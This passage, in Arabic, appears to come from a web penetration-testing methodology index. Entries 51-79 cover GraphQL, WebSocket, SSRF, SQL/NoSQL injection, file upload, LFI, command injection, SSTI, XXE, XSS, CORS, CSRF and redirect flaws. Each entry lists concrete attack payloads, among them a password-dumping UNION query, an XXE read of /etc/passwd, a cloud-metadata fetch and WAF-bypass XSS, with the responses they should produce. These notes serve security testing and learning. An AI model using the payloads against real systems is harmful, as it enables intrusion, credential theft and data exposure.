  * **المسارات والـ Endpoints**: `/graphql`, `/api/graphql`, `/v1/graphql`, `/query`.
  * **الاستعلام**: إرسال طلب استعلام introspection:
    ```graphql
    {"query": "{__schema{types{name,fields{name}}}}"}
    ```
* **📡 في الـ Request**: `POST /graphql` مع حمولة فحص الـ Schema.
* **📥 في الـ Response**: عودة كامل هيكل قاعدة البيانات بما فيه من استعلامات سرية (Queries) وعمليات تعديل إدارية (Mutations)!
* **🔗 رابط الملف**: [[06-api-and-modern-web/02-graphql/introspection-and-schema-leaks|introspection-and-schema-leaks]]

---

### 52. GraphQL Batching Attacks
* **📖 التعريف**: إرسال مئات العمليات داخل مصفوفة JSON في طلب HTTP واحد لتجاوز حماية الـ Rate Limit.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: نقاط نهاية GraphQL التي تتيح تسجيل الدخول، استعادة الباسورد، وتخمين رموز الـ OTP.
  * **التركيبة**:
    ```json
    [
      {"query": "mutation { login(user:\"admin\", pass:\"pass1\") { token } }"},
      {"query": "mutation { login(user:\"admin\", pass:\"pass2\") { token } }"}
    ]
    ```
* **📡 في الـ Request**: إرسال مصفوفة من مئات الاستعلامات في طلب POST واحد.
* **📥 في الـ Response**: تنفيذ السيرفر لجميع المحاولات دفعة واحدة وإرجاع مصفوفة من الردود متجاوزاً جدار الحماية!
* **🔗 رابط الملف**: [[06-api-and-modern-web/02-graphql/batch-queries-auth-bypass|batch-queries-auth-bypass]]

---

### 53. GraphQL Circular Nested Query DoS
* **📖 التعريف**: استغلال العلاقات التكرارية بين الكائنات لإنشاء استعلام عميق جداً يستهلك معالج السيرفر.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: نقاط نهاية GraphQL التي تفتقر لتحديد الحد الأقصى لعمق الاستعلامات (`Query Depth Limiting`).
  * **الاستعلام المستهدف**:
    ```graphql
    query {
      user {
        friends {
          friends {
            friends {
              friends {
                name
              }
            }
          }
        }
      }
    }
    ```
* **📡 في الـ Request**: إرسال استعلام متداخل لـ 20 أو 30 مستوى في الـ Body.
* **📥 في الـ Response**: استهلاك معالج السيرفر بنسبة 100% وحدوث حجب خدمة وتوقف الموقع عن العمل!
* **🔗 رابط الملف**: [[06-api-and-modern-web/02-graphql/nested-query-dos|nested-query-dos]]

---

### 54. Cross-Site WebSocket Hijacking (CSWSH)
* **📖 التعريف**: عدم فحص ترويسة `Origin` أثناء ترقية اتصال الويب سوكيت مما يتيح لموقع خارجي سرقة بيانات المحادثات الحية.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: منصات الشات المباشر، التداول والأسهم اللحظية، وأنظمة الإشعارات الحية عبر بروتوكول `wss://`.
  * **المسارات والـ Endpoints**: `/ws`, `/socket.io/`, `/chat`, `/cable`.
  * **الشرط الأساسي**: اعتماد الاتصال على كوكيز الجلسة (`SameSite=None` أو بدون علم) مع غياب فحص ترويسة `Origin`.
* **📡 في الـ Request**: طلب مصافحة WebSocket يحتوي على ترويسة `Origin: https://evil.com`.
* **📥 في الـ Response**: استجابة `101 Switching Protocols` وقبول السيرفر للاتصال، مما يسمح لك بسحب رسائل الضحية الحية!
* **🔗 رابط الملف**: [[06-api-and-modern-web/03-websockets/cross-site-websocket-hijacking|cross-site-websocket-hijacking]]

---

### 55. WebSocket Frame Injection
* **📖 التعريف**: غياب التعقيم للرسائل المتبادلة عبر WebSocket مما يسمح بحقن أوامر XSS أو SQLi داخل القناة الحية.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: المحادثات الجماعية، ألعاب الويب التفاعلية، وغرف الدعم الفني المباشرة.
  * **المدخلات**: إطارات الرسائل (Frames) في تبويب WebSockets في Burp Suite.
* **📡 في الـ Request**: إرسال إطار يحتوي على حمولة: `{"message": "<svg/onload=alert(document.cookie)>"}` أو حمولة SQLi.
* **📥 في الـ Response**: تنفيذ الكود فوراً في متصفحات جميع المستخدمين المتصلين بنفس الغرفة!
* **🔗 رابط الملف**: [[06-api-and-modern-web/03-websockets/unauthenticated-frames-and-injection|unauthenticated-frames-and-injection]]

---

### 56. Prototype Pollution
* **📖 التعريف**: إمكانية حقن الخاصية `__proto__` في كائنات JavaScript في بيئة Node.js أو المتصفح لتعديل سلوك كل الكائنات في النظام.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: التطبيقات المبنية بـ Node.js أو المتصفح التي تقوم بعمل دمج متكرر لكائنات الـ JSON (Deep Merge / Clone).
  * **المسارات والـ Endpoints**: أي استدعاء JSON يقبل كائنات معقدة ومتداخلة (`POST`, `PUT`, `PATCH`).
  * **الحمولات المشهورة**:
    * `{"__proto__": {"isAdmin": true}}`
    * `{"constructor": {"prototype": {"isAdmin": true}}}`
    * للوصول إلى RCE في Node.js: حقن متغيرات بيئة مثل `NODE_OPTIONS` في شل النظام!
* **📡 في الـ Request**: إرسال كائن JSON يحتوي على خاصية `__proto__` محقونة.
* **📥 في الـ Response**: تحول كل كائنات النظام لامتلاك هذه الخاصية، وتصعيد الصلاحيات لمدير أو تنفيذ أوامر في السيرفر!
* **🔗 رابط الملف**: [[06-api-and-modern-web/04-prototype-pollution/prototype-pollution|prototype-pollution]]

---

## 6️⃣ 🖥️ ثغرات جانب الخادم الحرجة (Server-Side Critical Bugs)

### 57. Cloud Metadata SSRF (`169.254.169.254`)
* **📖 التعريف**: إجبار السيرفر على طلب عنوان شبكة السحابة المحلية لسحب مفاتيح الاعتماد السرية (AWS/GCP/Azure).
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: أي ميزة تقبل رابطاً خارجياً يجلبه السيرفر:
    * استيراد صورة عبر رابط (`Import via URL`)
    * إعدادات الـ Webhooks
    * جلب بيانات الموقع عبر رابط RSS أو Sitemap
    * ميزات فحص الروابط ومعاينة المواقع (Link Preview)
  * **أسماء المعاملات المستهدفة**: `url=`, `uri=`, `target=`, `dest=`, `webhook=`, `callback=`, `fetch=`, `import=`, `feed=`, `avatar_url=`.
  * **عناوين الميتاداتا السحابية**:
    * **AWS**: `http://169.254.169.254/latest/meta-data/iam/security-credentials/`
    * **GCP**: `http://metadata.google.internal/computeMetadata/v1/` (مع ترويسة `Metadata-Flavor: Google`)
    * **Azure**: `http://169.254.169.254/metadata/instance?api-version=2021-02-01`
* **📡 في الـ Request**: إرسال رابط الميتاداتا في المعامل: `url=http://169.254.169.254/latest/meta-data/`.
* **📥 في الـ Response**: عودة مفاتيح الـ IAM السحابية (`AccessKeyId`, `SecretAccessKey`, `Token`) في جسم الرد!
* **🔗 رابط الملف**: [[07-server-side-vulnerabilities/01-ssrf/cloud-metadata-169-254|cloud-metadata-169-254]]

---

### 58. SSRF Filter Bypass & DNS Rebinding
* **📖 التعريف**: تجاوز القائمة السوداء لعناوين الـ IP المحظورة باستخدام تمويه الأرقام أو تقنية DNS Rebinding.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: نفس ميزات الـ SSRF أعلاه ولكن عندما يظهر لك خطأ: `"IP address not allowed"` أو `"Localhost is blocked"`.
  * **طرق التجاوز الشهيرة**:
    * **التمويه العددي (Decimal IP)**: `http://2130706433/` (وهو `127.0.0.1`).
    * **عناوين IPv6**: `http://[::1]/` أو `http://[0:0:0:0:0:ffff:127.0.0.1]/`.
    * **عناوين النطاقات المترجمة تلقائياً**: `http://127.0.0.1.nip.io` أو `http://localtest.me`.
    * **إعادة التوجيه (302 Redirect)**: رفع ملف PHP على موقعك يحتوي على `header("Location: http://169.254.169.254");`.
    * **DNS Rebinding**: استضافة نطاق يرجع IP مسموحاً في أول استعلام، ثم يرجع `127.0.0.1` في الاستعلام الثاني!
* **📡 في الـ Request**: إرسال الرابط المموه أو رابط الـ DNS Rebinding في المعامل.
* **📥 في الـ Response**: تخطي جدار الحماية وعودة استجابة الخدمات الداخلية بنجاح!
* **🔗 رابط الملف**: [[07-server-side-vulnerabilities/01-ssrf/ip-encoding-and-dns-rebinding|ip-encoding-and-dns-rebinding]]

---

### 59. Blind / Out-of-Band SSRF
* **📖 التعريف**: ثغرة SSRF لا ترجع بيانات في استجابة HTTP بل تجري اتصالاً خارجياً فقط نلتقطه عبر خادم خارجي.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: عمليات المعالجة غير المتزامنة في الخلفية (Background Workers):
    * اشتراكات الـ Webhooks
    * معالجة ملفات الفيديو والصور عبر الروابط
    * تحويل ملفات الـ PDF
    * بروتوكولات المراسلة والبريد الإلكتروني (SMTP, LDAP, DNS)
* **📡 في الـ Request**: إرسال نطاق Burp Collaborator: `url=http://your-id.oastify.com`.
* **📥 في الـ Response**: استجابة `200 Accepted` من السيرفر، وظهور اتصالات DNS و HTTP فورية في تبويب **Collaborator**!
* **🔗 رابط الملف**: [[07-server-side-vulnerabilities/01-ssrf/blind-ssrf-collaborator|blind-ssrf-collaborator]]

---

### 60. Headless Chrome & PDF Generator SSRF / LFI
* **📖 التعريف**: استغلال محركات توليد الفواتير (Headless Chrome) لتشغيل أكواد HTML تقرأ ملفات السيرفر أو تطلب الميتاداتا.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: تصدير الفواتير PDF، تحميل التذاكر الإلكترونية، تحويل السيرة الذاتية لـ PDF، تصدير التقارير المالية.
  * **الحقول التي تنعكس في الـ PDF**:
    * اسم المستخدم، العنوان، الملاحظات الإضافية في الفاتورة، وصف المنتجات.
  * **الحمولات القاتلة**:
    * قراءة الملفات المحلية: `<iframe src="file:///etc/passwd" width="800" height="500"></iframe>`
    * سحب الميتاداتا: `<script>fetch('http://169.254.169.254/...').then(r=>r.text()).then(t=>document.write(t))</script>`
* **📡 في الـ Request**: إدخال كود الـ HTML في الحقول التي تطبع داخل ملف الـ PDF.
* **📥 في الـ Response**: فتح ملف الـ PDF الناتج ورؤية محتويات ملف `/etc/passwd` مطبوعة داخل المستند!
* **🔗 رابط الملف**: [[07-server-side-vulnerabilities/01-ssrf/pdf-generators-headless-chrome-ssrf|pdf-generators-headless-chrome-ssrf]]

---

### 61. Union & Error-Based SQL Injection
* **📖 التعريف**: كسر استعلام SQL في قاعدة البيانات وسحب البيانات عبر دمج الاستعلامات أو عبر رسائل الخطأ التفصيلية.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: محركات البحث، الفلترة حسب التصنيف، الترتيب حسب السعر أو التاريخ، وصفحات عرض المنتجات الفردية.
  * **أسماء المعاملات**: `?q=`, `?search=`, `?cat=`, `?category=`, `?sort=`, `?order=`, `?filter=`, `?id=`.
  * **التقنيات المستهدفة**: MySQL, PostgreSQL, Microsoft SQL Server, Oracle, SQLite.
* **📡 في الـ Request**: إرسال علامة كسر الاستعلام `'` أو `"` أو حمولة الدمج:
  `?cat=1' UNION SELECT 1,username,password,4 FROM users-- -`
* **📥 في الـ Response**:
  * في Error-Based: ظهور رسالة خطأ صريحة: `You have an error in your SQL syntax` أو `pg_query(): Query failed`.
  * في Union-Based: ظهور كلمات المرور والبيانات السرية مطبوعة مباشرة على شاشة الموقع!
* **🔗 رابط الملف**: [[07-server-side-vulnerabilities/02-sql-and-nosql-injection/union-and-error-based-sqli|union-and-error-based-sqli]]

---

### 62. Blind Boolean & Time-Based SQL Injection
* **📖 التعريف**: حقن شروط SQL في الخلفية واستنتاج البيانات عبر تغيير محتوى الصفحة أو تأخير وقت الاستجابة.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: بوابات الدخول، استعلامات التتبع، فحص الكوكيز في السيرفر، وأي معامل قاعدة بيانات لا يطبع مخرجات على الشاشة.
  * **المعاملات والترويسات**: `Cookie: TrackingId=...`, `User-Agent: ...`, `X-Forwarded-For: ...`, `?id=1`.
  * **الحمولات الزمنية الشهيرة**:
    * MySQL: `1' AND SLEEP(10)-- -`
    * PostgreSQL: `1' || pg_sleep(10)--`
    * MSSQL: `1'; WAITFOR DELAY '0:0:10'--`
* **📡 في الـ Request**: حقن دالة التأخير الزمني في المعامل أو الكوكي.
* **📥 في الـ Response**: تأخر استجابة السيرفر لمدة 10 ثوانٍ بالضبط يثبت أن السيرفر نفذ الأمر بنجاح!
* **🔗 رابط الملف**: [[07-server-side-vulnerabilities/02-sql-and-nosql-injection/blind-and-time-based-sqli|blind-and-time-based-sqli]]

---

### 63. NoSQL & MongoDB Operator Injection
* **📖 التعريف**: تمرير كائنات ومشغلات NoSQL داخل JSON لتجاوز منطق الاستعلامات في قواعد MongoDB.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: تسجيل الدخول، البحث، وفلترة المنتجات في التطبيقات المبنية بـ Node.js / Express / MongoDB / Mongoose.
  * **المسارات والـ Endpoints**: `/api/auth/login`, `/api/users/search`.
  * **المشغلات القاتلة**:
    * مشغل عدم التطابق: `{"password": {"$ne": null}}` (يتجاوز كلمة المرور فوراً!)
    * مشغل التعبير النمطي: `{"password": {"$regex": "^a.*"}}` (لتخمين كلمة المرور حرفاً بحرف!)
* **📡 في الـ Request**: استبدال القيمة النصية بكائن JSON في طلب تسجيل الدخول:
  ```json
  {"username": "admin", "password": {"$ne": null}}
  ```
* **📥 في الـ Response**: نجاح تسجيل الدخول بحساب المدير دون معرفة كلمة السر!
* **🔗 رابط الملف**: [[07-server-side-vulnerabilities/02-sql-and-nosql-injection/nosql-json-operator-injection|nosql-json-operator-injection]]

---

### 64. Unrestricted File Upload & Extension Bypasses
* **📖 التعريف**: رفع ملف تنفيذي (مثل `.php`, `.jsp`, `.aspx`) إلى السيرفر وتجاوز فحص الامتداد ونوع المحتوى للوصول لـ RCE.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: رفع الصور الشخصية (Avatars)، رفع السيرة الذاتية (CV / Resume)، رفع المرفقات في تذاكر الدعم، واستيراد ملفات الإكسل.
  * **طرق التجاوز الشهيرة**:
    * امتدادات بديلة: `.phtml`, `.php5`, `.php7`, `.phar`, `.jspx`, `.ashx`, `.config`.
    * الامتداد المزدوج: `shell.php.jpg` أو `shell.jpg.php`.
    * محرف البايت الصفري (Null Byte): `shell.php%00.jpg`.
    * تزوير نوع المحتوى: ترك الامتداد `.php` مع إرسال `Content-Type: image/jpeg`.
* **📡 في الـ Request**: تعديل ترويسات جزء الرفع في Burp Suite:
  ```http
  Content-Disposition: form-data; name="avatar"; filename="shell.phtml"
  Content-Type: image/jpeg
  ```
* **📥 في الـ Response**: استجابة `200 OK` ورابط مباشر للملف المرفوع، وبمجرد فتحه ينفذ أوامر الشل في السيرفر!
* **🔗 رابط الملف**: [[07-server-side-vulnerabilities/03-file-upload-and-traversal/extension-and-mime-bypasses|extension-and-mime-bypasses]]

---

### 65. Image Polyglot & SVG XSS / XXE Upload
* **📖 التعريف**: رفع ملف صورة من نوع SVG يحتوي على كود جافاسكريبت أو كيانات XML خارجية لأن المتصفح والسيرفر يعاملانه كـ XML.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: شاشات رفع الصور الشخصية، شعارات الشركات، والرموز التعبيرية.
  * **الحمولات**:
    * **Stored XSS**: ملف صورة SVG يحتوي على:
      ```xml
      <svg xmlns="http://www.w3.org/2000/svg">
        <script>alert(document.domain)</script>
      </svg>
      ```
    * **XXE**: صورة SVG تحتوي على كيان خارجي لقراءة ملفات السيرفر عند معالجة أبعاد الصورة.
* **📡 في الـ Request**: رفع ملف بالامتداد `.svg` أو صورة هجينة تجمع بين رأس JPEG وكود SVG.
* **📥 في الـ Response**: فتح رابط الصورة في المتصفح ينفذ كود الـ XSS فوراً ويسرق كوكيز وجلسة المستخدم!
* **🔗 رابط الملف**: [[07-server-side-vulnerabilities/03-file-upload-and-traversal/polyglot-and-svg-xss|polyglot-and-svg-xss]]

---

### 66. Path Traversal & Local File Inclusion (LFI to RCE)
* **📖 التعريف**: استغلال مسار غير معقم للخروج من مجلد الويب وقراءة ملفات نظام التشغيل المحلية أو تضمينها لتنفيذ الأوامر.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: دوال تحميل المستندات، محددات اللغات والقوالب، ومعاينات الصور والتقارير.
  * **أسماء المعاملات**: `?file=`, `?page=`, `?doc=`, `?template=`, `?path=`, `?folder=`, `?load=`.
  * **الحمولات وطرق التجاوز**:
    * التجاوز العميق: `../../../../../../../../etc/passwd`
    * الترميز المزدوج: `..%252f..%252f..%252fetc/passwd`
    * فلاتر PHP: `php://filter/convert.base64-encode/resource=config.php`
    * تسميم السجلات (Log Poisoning): كتابة شل في User-Agent ثم تضمين ملف `/var/log/apache2/access.log`.
* **📡 في الـ Request**: إرسال حمولة المسار في المعامل.
* **📥 في الـ Response**: ظهور محتويات ملف `/etc/passwd` (مثل `root:x:0:0:...`) أو كود ملفات الـ PHP الأصلية مشفرة بـ Base64!
* **🔗 رابط الملف**: [[07-server-side-vulnerabilities/03-file-upload-and-traversal/path-traversal-and-lfi|path-traversal-and-lfi]]

---

### 67. OS Command Injection (RCE)
* **📖 التعريف**: تمرير مدخل المستخدم مباشرة إلى دوال شل النظام (مثل `system()`, `exec()`) دون تعقيم، مما يتيح تنفيذ أوامر السيرفر.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: أدوات فحص الاتصال (Ping / Traceroute)، دوال تحويل صيغ الفيديو (ffmpeg)، ضغط وتحميل المجلدات (zip/tar)، وإرسال الرسائل عبر أدوات النظام (sendmail).
  * **أسماء المعاملات**: `ip=`, `host=`, `domain=`, `file=`, `cmd=`, `exec=`, `run=`.
  * **رموز الفصل القاتلة**: `;`, `|`, `||`, `&`, `&&`, `$()`, ` `` `.
* **📡 في الـ Request**: إرسال حمولة: `127.0.0.1; whoami` أو `test.jpg | id` أو `8.8.8.8; sleep 10`.
* **📥 في الـ Response**: ظهور مخرجات أوامر النظام في الرد: `uid=33(www-data) gid=33(www-data)` أو تأخر الاستجابة!
* **🔗 رابط الملف**: [[07-server-side-vulnerabilities/04-command-injection-and-ssti/os-command-injection|os-command-injection]]

---

### 68. Server-Side Template Injection (SSTI to RCE)
* **📖 التعريف**: تفسير السيرفر لمدخلات العميل ككود داخل محركات القوالب (Jinja2, Twig, FreeMarker, Velocity).
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: معاينات قوالب البريد الإلكتروني، شاشات تخصيص النصوص الترحيبية، والرسائل التفاعلية.
  * **المحركات واللغات**: Python (Jinja2 / Flask / Django), PHP (Twig / Smarty), Java (FreeMarker / Velocity / Thymeleaf).
  * **حمولات الكشف السريعة**:
    * `{{7*7}}` أو `${7*7}` أو `<%= 7*7 %>` أو `#{7*7}`.
* **📡 في الـ Request**: حقن تعبيرات برمجية داخل الحقول النصية التي تنعكس في القالب.
* **📥 في الـ Response**: ظهور الناتج الحسابي `49` في نص الصفحة يثبت معالجة القالب للكود، والانتقال لحمولات تشغيل أوامر النظام (RCE)!
* **🔗 رابط الملف**: [[07-server-side-vulnerabilities/04-command-injection-and-ssti/template-injection-jinja-twig|template-injection-jinja-twig]]

---

### 69. Insecure Deserialization
* **📖 التعريف**: فك تسلسل كائنات برمجية مرسلة من العميل دون التحقق، مما يؤدي لبناء كائنات ضارة تنفذ أوامر في الذاكرة.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: جلسات الكوكيز الموقعة بكائنات، نقل البيانات بين الميكروسيرفس، واستعادة حالة الصفحات (ASP.NET ViewState).
  * **البصمات المشهورة**:
    * **Java**: تبدأ بـ `rO0AB...` في Base64 أو محارف `AC ED 00 05` في Hex.
    * **PHP**: تبدأ بـ `O:4:"User":...` أو `a:2:{...}`.
    * **Python**: مكتبة `pickle` وتبدأ بـ `(dp0...` أو بايتات البكل.
* **📡 في الـ Request**: استبدال الكائن المسلسل بكائن ملغم مولد بأداة `ysoserial` (Java) أو `phpggc` (PHP).
* **📥 في الـ Response**: تنفيذ أوامر نظام التشغيل فوراً واتصال السيرفر بجهازك!
* **🔗 رابط الملف**: [[07-server-side-vulnerabilities/04-command-injection-and-ssti/insecure-deserialization|insecure-deserialization]]

---

### 70. XML External Entity (XXE Injection)
* **📖 التعريف**: معالجة محلل الـ XML للكيانات الخارجية مما يتيح قراءة الملفات المحلية أو تنفيذ SSRF.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: استيراد ملفات Microsoft Office الحديثة (`.xlsx`, `.docx`)، خدمات الويب القديمة (SOAP)، ميزات استيراد ملفات XML، والتحويل من JSON إلى XML.
  * **المسارات والـ Endpoints**: مسارات تقبل `Content-Type: application/xml` أو `text/xml`.
  * **الحمولة القاتلة**:
    ```xml
    <?xml version="1.0" encoding="UTF-8"?>
    <!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
    <stockCheck><productId>&xxe;</productId></stockCheck>
    ```
* **📡 في الـ Request**: إرسال حمولة الـ XML المحقونة بالكيان الخارجي في جسم الطلب.
* **📥 في الـ Response**: عودة محتويات ملف النظام في الرد أو اتصال السيرفر بـ Burp Collaborator!
* **🔗 رابط الملف**: [[07-server-side-vulnerabilities/05-xxe-injection/xxe-injection|xxe-injection]]

---

## 7️⃣ 💻 ثغرات جانب العميل والمتصفح (Client-Side Vulnerabilities)

### 71. Reflected Cross-Site Scripting (Reflected XSS)
* **📖 التعريف**: انعكاس مدخل المستخدم في نفس استجابة الـ HTML دون تعقيم، مما ينفذ كود JavaScript في متصفح الضحية.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: شريط البحث في الموقع، رسائل الخطأ والتنبيهات، معاملات التصفية والترتيب، ومعاملات التوجيه.
  * **أسماء المعاملات**: `?q=`, `?query=`, `?search=`, `?msg=`, `?error=`, `?keyword=`, `?filter=`, `?p=`.
* **📡 في الـ Request**: إرسال رمز تجريبي: `?q=test"><svg/onload=confirm(origin)>`.
* **📥 في الـ Response**: ظهور الرمز تماماً داخل كود الـ HTML في الـ Response دون تحويله إلى كينونات (`&lt; &gt;`) وتنفيذ الكود!
* **🔗 رابط الملف**: [[08-client-side-vulnerabilities/01-xss/reflected-xss-methodology|reflected-xss-methodology]]

---

### 72. Stored Cross-Site Scripting (Stored / Blind XSS)
* **📖 التعريف**: حفظ الكود الخبيث في قاعدة البيانات ليُعرض ويُنفذ لاحقاً في متصفح كل من يفتح الصفحة (بما فيهم المدير).
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: التعليقات على المقالات، الاسم الأول والأخير، نبذة عني في الملف الشخصي (Bio)، تذاكر الدعم الفني، تفاصيل عنوان الشحن، وسجلات التدقيق (Audit Logs).
  * **Blind XSS**: حقن حمولة XSS في خانة "اسم المؤسسة" أو "تذكرة الدعم"، فتنطلق وتنفذ بعد 3 ساعات في متصفح المدير داخل لوحة تحكم الإدارة المغلقة!
* **📡 في الـ Request**: إرسال حمولة جافاسكريبت داخل حقل نصي يتم حفظه في النظام (مثل حمولات XSS Hunter).
* **📥 في الـ Response**: تنفيذ الكود وانبثاق النافذة تلقائياً عند فتح صفحة الملف أو لوحة الإدارة وسرقة كوكيز الجلسة!
* **🔗 رابط الملف**: [[08-client-side-vulnerabilities/01-xss/stored-xss-methodology|stored-xss-methodology]]

---

### 73. DOM-Based Cross-Site Scripting (DOM XSS)
* **📖 التعريف**: قراءة كود الـ JavaScript في المتصفح لمدخل غير معقم من مصدر (Source) وتمريره لمصب خطير (Sink) دون المرور بالسيرفر.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: تطبيقات الصفحة الواحدة (SPA) المبنية بـ React / Vue / Angular أو Vanilla JS التي تتعامل مع الروابط ديناميكياً.
  * **المصادر (Sources)**: `location.search`, `location.hash`, `location.href`, `document.referrer`, `window.name`.
  * **المصبات الخطيرة (Sinks)**: `innerHTML`, `outerHTML`, `document.write()`, `eval()`, `setTimeout()`, `location.href`.
* **📡 في الـ Request**: رابط يحتوي على هاش أو معامل: `https://target.com/#<img src=x onerror=alert(1)>`.
* **📥 في الـ Response**: فحص أدوات المطور (F12) يظهر تمرير النص لدوال خطيرة وتشغيل الكود داخل المتصفح مباشرة!
* **🔗 رابط الملف**: [[08-client-side-vulnerabilities/01-xss/dom-xss-sources-and-sinks|dom-xss-sources-and-sinks]]

---

### 74. XSS WAF Bypass & Polyglot Payloads
* **📖 التعريف**: تجاوز فلاتر جدران الحماية WAF عبر استخدام ترميزات غير قياسية أو وسوم وأحداث HTML غير مراقبة.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: أي حقل يعكس مدخلاتك لكنه يمنع كلمات مثل `<script>` أو `onerror` ويرجع كود `403 Forbidden` من Cloudflare أو Akamai.
  * **الحيل الميدانية**:
    * استخدام وسوم غير تقليدية: `<details/open/ontoggle=alert(1)>`
    * وسوم الصوت والفيديو: `<audio src=x onerror=alert(1)>`
    * ترميز الحروف أو إخفاء الدوال: `window['al'+'ert'](1)`
* **📡 في الـ Request**: إرسال وسوم نادرة بدون مسافات أو بترميزات خاصة.
* **📥 في الـ Response**: تجاوز الـ WAF وانعكاس الحمولة بنجاح وتنفيذ الكود في المتصفح!
* **🔗 رابط الملف**: [[08-client-side-vulnerabilities/01-xss/waf-bypass-and-payloads|waf-bypass-and-payloads]]

---

### 75. PostMessage DOM Vulnerabilities
* **📖 التعريف**: استقبال رسائل من نوافذ خارجية عبر `window.postMessage` دون التحقق من هوية المصدر `event.origin`.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: ميزات تسجيل الدخول عبر النوافذ المنبثقة (Popup SSO)، بوابات الدفع المدمجة في iframes، والتخاطب بين النطاقات الفرعية.
  * **الكود المعرض للخطر في ملفات الـ JS**:
    ```javascript
    window.addEventListener("message", function(e) {
      // غياب شرط: if (e.origin !== "https://target.com") return;
      document.getElementById("data").innerHTML = e.data; // ثغرة DOM XSS!
    });
    ```
* **📡 في الـ Request**: فحص ملفات الجافاسكريبت والبحث عن دالة `addEventListener("message")`.
* **📥 في الـ Response**: استدعاء النافذة من موقع خارجي وإرسال رسالة خبيثة لتنفيذ XSS أو سرقة توكنات OAuth المسربة!
* **🔗 رابط الملف**: [[08-client-side-vulnerabilities/04-postmessage-and-dom/postmessage-vulnerabilities|postmessage-vulnerabilities]]

---

### 76. CORS Misconfiguration
* **📖 التعريف**: خطأ في إعدادات مشاركة الموارد يسمح لمواقع خارجية بقراءة بيانات الـ API الحساسة للمستخدم.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: جميع واجهات الـ REST API التي تعيد بيانات حساسة للمستخدم (`/api/v1/user`, `/api/billing`, `/api/profile`).
  * **الأخطاء القاتلة في الترويسات**:
    * الثقة بأي نطاق مرسل: إرسال `Origin: https://evil.com` وانعكاسه في الرد.
    * الثقة بـ Null: إرسال `Origin: null` وقبوله.
    * الثقة بالنطاقات الفرعية: إرسال `Origin: https://target.com.evil.com`.
* **📡 في الـ Request**: إرسال ترويسة `Origin: https://evil.com` أو `Origin: null`.
* **📥 في الـ Response**: استجابة تحتوي على `Access-Control-Allow-Origin: https://evil.com` مع `Access-Control-Allow-Credentials: true`!
* **🔗 رابط الملف**: [[08-client-side-vulnerabilities/02-csrf-and-cors/cors-null-and-subdomain-exploits|cors-null-and-subdomain-exploits]]

---

### 77. CSRF & SameSite Cookie Bypasses
* **📖 التعريف**: إجبار متصفح الضحية على إرسال طلب يغير بيانات حساسة (كالبريد أو كلمة المرور) معتمداً على الكوكيز التلقائية.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: تغيير البريد الإلكتروني، تغيير كلمة المرور، تحويل الأموال، وحذف الحسابات.
  * **الشروط الأساسية**:
    * غياب ترويسة أو توكن الحماية ضد CSRF (`X-CSRF-Token` أو حقل مخفي).
    * كوكي الجلسة يحتوي على `SameSite=None` أو `SameSite=Lax` مع إمكانية تحويل الطلب إلى `GET`.
* **📡 في الـ Request**: إرسال نموذج HTML `<form action="..." method="POST">` من موقعك الخارجي دون ترويسة حماية.
* **📥 في الـ Response**: تنفيذ العملية في حساب الضحية بنجاح (`200 OK`) بمجرد زيارته لصفحتك!
* **🔗 رابط الملف**: [[08-client-side-vulnerabilities/02-csrf-and-cors/samesite-and-csrf-bypasses|samesite-and-csrf-bypasses]]

---

### 78. Open Redirect & OAuth Token Stealing
* **📖 التعريف**: إعادة توجيه المتصفح إلى رابط خارجي يحدده معامل غير معقم، مما يتيح خداع الضحية أو سرقة توكنات المصادقة.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: روابط تسجيل الدخول والخروج، تحويلات اللغة، ومسارات تتبع الروابط الخارجية.
  * **أسماء المعاملات المستهدفة**: `?redirect=`, `?url=`, `?next=`, `?returnTo=`, `?target=`, `?dest=`, `?goto=`.
  * **طرق التجاوز الشهيرة**:
    * `//evil.com`
    * `https://target.com@evil.com`
    * `https://target.com/login?redirect=javascript:alert(1)`
* **📡 في الـ Request**: إرسال رابط خارجي في المعامل.
* **📥 في الـ Response**: استجابة `302 Found` وترويسة `Location: https://evil.com`!
* **🔗 رابط الملف**: [[08-client-side-vulnerabilities/03-open-redirect-and-clickjacking/open-redirect-oauth-stealing|open-redirect-oauth-stealing]]

---

### 79. Clickjacking (UI Redressing)
* **📖 التعريف**: غياب ترويسات الحماية التي تمنع وضع الموقع داخل إطار `<iframe>` شفاف فوق موقع المهاجم لخداع الضحية بالنقر.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: جميع الصفحات التي تحتوي على أزرار حساسة تؤدي لعمليات بنقرة واحدة:
    * زر "تأكيد الدفع" أو "شراء الآن بنقرة واحدة"
    * زر "حذف الحساب نهائياً"
    * أزرار إعطاء الصلاحيات وتفويض التطبيقات (OAuth Authorization)
  * **الترويسات المفقودة الواجب فحصها**:
    * غياب ترويسة `X-Frame-Options: DENY` أو `SAMEORIGIN`.
    * غياب توجيه `Content-Security-Policy: frame-ancestors 'self'`.
